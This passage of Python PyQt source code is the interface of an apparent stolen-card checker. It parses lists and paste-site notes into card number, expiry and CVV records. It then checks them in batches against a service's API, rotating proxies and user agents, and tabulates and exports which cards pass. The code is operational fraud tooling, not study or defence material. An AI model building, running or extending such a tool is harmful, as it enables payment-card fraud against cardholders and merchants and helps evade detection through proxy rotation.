            self._backdrop.setGeometry(self.centralWidget().rect())

    def _toggle_rain(self) -> None:
        next_state = not self._backdrop.is_rain_enabled()
        self._backdrop.set_rain_enabled(next_state)
        self._rain_btn.setText("RAIN: ON" if next_state else "RAIN: OFF")

    def _log(self, tag: str, message: str) -> None:
        stamp = time.strftime("%H:%M:%S")
        self._log_view.appendPlainText(f"[{stamp}] [{tag}] {message}")

    def _load_queue_file(self) -> None:
        path, _ = QFileDialog.getOpenFileName(
            self, "Select Input List", "", "Text Files (*.txt *.csv);;All Files (*)"
        )
        if not path:
            return
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            content = f.read()
        records = extract_records(content)
        if records:
            self._queue_edit.setPlainText("\n".join(r.formatted() for r in records))
            self._log("IO", f"Loaded {path} -> regex extracted {len(records)} records (number|MM/YY|cvv).")
        else:
            self._queue_edit.setPlainText(content)
            self._log("IO", f"Loaded raw text from {path} (0 regex matches).")

    def _fetch_inote(self) -> None:
        url = self._inote_input.text().strip()
        if not url:
            self._log("WARN", "Enter an inote.net URL first (e.g. https://inote.net/Nc3mFhDKQW).")
            return
        if self._inote_worker and self._inote_worker.isRunning():
            self._log("WARN", "Fetch already in progress.")
            return
        self._inote_btn.setEnabled(False)
        self._inote_btn.setText("FETCHING...")
        self._log("NET", f"Fetching inote: {url}")
        self._inote_worker = InoteFetchWorker(url)
        self._inote_worker.finished_ok.connect(self._on_inote_ok)
        self._inote_worker.finished_err.connect(self._on_inote_err)
        self._inote_worker.start()

    def _on_inote_ok(self, raw_text: str, records: list) -> None:
        self._inote_btn.setEnabled(True)
        self._inote_btn.setText("FETCH INOTE")
        if not raw_text.strip():
            self._status_badge.setText("[INOTE: EMPTY]")
            self._status_badge.setStyleSheet("font-weight: bold; color: #e3ff42;")
            self._log("WARN", "Fetched inote is empty (note has no saved content on server).")
            return
        if records:
            self._queue_edit.setPlainText("\n".join(r.formatted() for r in records))
            self._status_badge.setText(f"[INOTE: {len(records)} PARSED]")
            self._status_badge.setStyleSheet("font-weight: bold; color: #00ff41;")
            self._log("NET", f"Fetched inote -> regex extracted {len(records)} records.")
        else:
            self._queue_edit.setPlainText(raw_text)
            self._status_badge.setText("[INOTE: RAW LOADED]")
            self._status_badge.setStyleSheet("font-weight: bold; color: #e3ff42;")
            self._log("NET", f"Fetched inote ({len(raw_text.splitlines())} lines, 0 regex matches).")

    def _on_inote_err(self, err_msg: str) -> None:
        self._inote_btn.setEnabled(True)
        self._inote_btn.setText("FETCH INOTE")
        self._log("ERR", f"inote fetch failed: {err_msg}")

    def _regex_parse_queue(self) -> None:
        raw = self._queue_edit.toPlainText()
        records = extract_records(raw)
        if not records:
            self._log("WARN", "Regex parse found 0 matching records (expected number|MM|YY|cvv...).")
            return
        self._queue_edit.setPlainText("\n".join(r.formatted() for r in records))
        self._log("REGEX", f"Extracted {len(records)} records -> number|MM/YY|cvv.")

    def _sync_ocproxy(self) -> None:
        proxies = load_ocproxy_proxies()
        if not proxies:
            self._log("WARN", "No enabled proxies found in OCProxyManager data/db.json.")
            return
        self._proxy_input.setText(", ".join(proxies))
        self._log("PROXY", f"Synced {len(proxies)} proxies from OCProxyManager.")

    def _start_run(self) -> None:
        if self._api_worker and self._api_worker.isRunning():
            self._log("WARN", "Worker is already running.")
            return

        lines = [ln.strip() for ln in self._queue_edit.toPlainText().splitlines() if ln.strip()]
        if not lines:
            self._log("WARN", "Queue is empty. Add at least one entry.")
            return

        self._queue = lines
        self._cursor = 0
        self._count_ok = 0
        self._count_warn = 0
        self._count_err = 0
        self._results_table.setRowCount(0)

        self._running = True
        self._paused = False
        self._start_ts = time.monotonic()

        self._stat_total.setText(str(len(self._queue)))
        self._stat_ok.setText("0")
        self._stat_warn.setText("0")
        self._stat_err.setText("0")
        self._stat_time.setText("00:00")

        self._start_btn.setEnabled(False)
        self._pause_btn.setEnabled(True)
        self._pause_btn.setText("PAUSE")
        self._stop_btn.setEnabled(True)
        self._status_badge.setText("[STATE: RUNNING]")
        self._status_badge.setStyleSheet("font-weight: bold; color: #00ff41;")

        plan = self._plan_combo.currentText()
        child_count = self._child_spin.value()
        proxy_text = self._proxy_input.text().strip()
        proxy_list = parse_proxy_list(proxy_text) if proxy_text else load_ocproxy_proxies()
        if not proxy_text and proxy_list:
            self._proxy_input.setText(", ".join(proxy_list))
            self._log("PROXY", f"Auto-synced {len(proxy_list)} proxies from OCProxyManager.")
        delay_ms = self._delay_spin.value()
        base_url = self._base_url_input.text().strip()

        self._log(
            "RUN",
            f"Started API batch: {len(self._queue)} items | plan={plan} | children={child_count}"
            + (f" | proxies={len(proxy_list)}" if proxy_list else " | mode=DIRECT"),
        )

        self._api_worker = ApiCheckWorker(
            queue=self._queue,
            base_url=base_url,
            plan=plan,
            child_count=child_count,
            proxy_list=proxy_list,
            delay_ms=delay_ms,
            user_agents=self._user_agents,
        )
        self._api_worker.item_processed.connect(self._on_item_processed)
        self._api_worker.log_emitted.connect(self._log)
        self._api_worker.batch_finished.connect(self._finish_run)
        self._api_worker.start()
        self._clock_timer.start(500)

    def _toggle_pause(self) -> None:
        if not self._running or not self._api_worker:
            return
        self._paused = not self._paused
        if self._paused:
            self._api_worker.pause()
            self._pause_btn.setText("RESUME")
            self._status_badge.setText("[STATE: PAUSED]")
            self._status_badge.setStyleSheet("font-weight: bold; color: #e3ff42;")
            self._log("RUN", "Paused.")
        else:
            self._api_worker.resume()
            self._pause_btn.setText("PAUSE")
            self._status_badge.setText("[STATE: RUNNING]")
            self._status_badge.setStyleSheet("font-weight: bold; color: #00ff41;")
            self._log("RUN", "Resumed.")

    def _stop_run(self) -> None:
        if not self._running:
            return
        self._stop_btn.setEnabled(False)
        self._pause_btn.setEnabled(False)
        self._status_badge.setText("[STATE: STOPPING]")
        self._status_badge.setStyleSheet("font-weight: bold; color: #e3ff42;")
        if self._api_worker and self._api_worker.isRunning():
            self._api_worker.stop()
        else:
            self._finish_run("STOPPED")

    def _finish_run(self, state_label: str) -> None:
        self._running = False
        self._paused = False
        self._clock_timer.stop()
        self._start_btn.setEnabled(True)
        self._pause_btn.setEnabled(False)
        self._pause_btn.setText("PAUSE")
        self._stop_btn.setEnabled(False)
        self._status_badge.setText(f"[STATE: {state_label}]")
        self._status_badge.setStyleSheet("font-weight: bold; color: #39d353;")
        self._log("RUN", f"Batch {state_label.lower()}.")

    def _update_elapsed(self) -> None:
        if not self._running:
            return
        secs = int(time.monotonic() - self._start_ts)
        self._stat_time.setText(f"{secs // 60:02d}:{secs % 60:02d}")

    def _on_item_processed(
        self,
        idx: int,
        num_val: str,
        date_val: str,
        cvv_val: str,
        status_code: str,
        detail: str,
        category: str,
    ) -> None:
        if category == "ok":
            self._count_ok += 1
        elif category == "warn":
            self._count_warn += 1
        else:
            self._count_err += 1

        row = self._results_table.rowCount()
        self._results_table.insertRow(row)
        self._results_table.setItem(row, 0, QTableWidgetItem(str(idx)))
        self._results_table.setItem(row, 1, QTableWidgetItem(num_val))
        self._results_table.setItem(row, 2, QTableWidgetItem(date_val))
        self._results_table.setItem(row, 3, QTableWidgetItem(cvv_val))
        self._results_table.setItem(row, 4, QTableWidgetItem(status_code))
        self._results_table.setItem(row, 5, QTableWidgetItem(detail))
        self._results_table.scrollToBottom()

        self._stat_ok.setText(str(self._count_ok))
        self._stat_warn.setText(str(self._count_warn))
        self._stat_err.setText(str(self._count_err))

    def closeEvent(self, event) -> None:
        if self._api_worker and self._api_worker.isRunning():
            self._api_worker.stop()
            self._api_worker.wait(2000)
        super().closeEvent(event)

    def _export_table(self) -> None:
        if self._results_table.rowCount() == 0:
            self._log("WARN", "No rows to export.")
            return
        path, _ = QFileDialog.getSaveFileName(
            self, "Export Results", "matrix_results.csv", "CSV Files (*.csv)"
        )
        if not path:
            return
        with open(path, "w", encoding="utf-8") as f:
            headers = [
                self._results_table.horizontalHeaderItem(c).text()
                for c in range(self._results_table.columnCount())
            ]
            f.write(",".join(headers) + "\n")
            for r in range(self._results_table.rowCount()):
                cols = [
                    (self._results_table.item(r, c).text() if self._results_table.item(r, c) else "")
                    .replace('"', '""')
                    for c in range(self._results_table.columnCount())
                ]
                f.write(",".join(f'"{val}"' for val in cols) + "\n")
        self._log("IO", f"Exported {self._results_table.rowCount()} rows to {path}")


def main() -> int:
    app = QApplication(sys.argv)
    win = MatrixConsoleWindow()
    win.show()
    return app.exec()


if __name__ == "__main__":
    raise SystemExit(main())
